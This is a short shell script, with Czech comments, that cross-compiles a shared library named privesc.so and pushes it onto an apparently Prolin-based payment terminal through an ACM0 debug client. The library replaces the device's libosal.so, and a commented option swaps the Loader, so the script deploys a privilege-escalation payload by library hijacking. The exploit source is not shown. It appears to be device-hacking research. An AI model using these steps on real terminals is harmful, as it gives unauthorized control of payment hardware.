rm privesc.so

arm-none-eabi-gcc -shared -fPIC -I /usr/arm-linux-gnueabi/include/  -o privesc.so hodiny.c -nostartfiles -static 

python3 /home/prolin-xcb-client/client.py ACM0 push privesc.so /data/app/MAINAPP/lib/libosal.so
python3 /home/prolin-xcb-client/client.py ACM0 push breitling24.bmp /data/app/MAINAPP/breitling24.bmp

# jeden y tehle dolnich se musi pustit v L je zaloha puvodniho Loader - novy Loader je script
# python3 /home/prolin-xcb-client/client.py ACM0 push L /data/app/MAINAPP/L 
# python3 /home/prolin-xcb-client/client.py ACM0 push Loader /data/app/MAINAPP/Loader
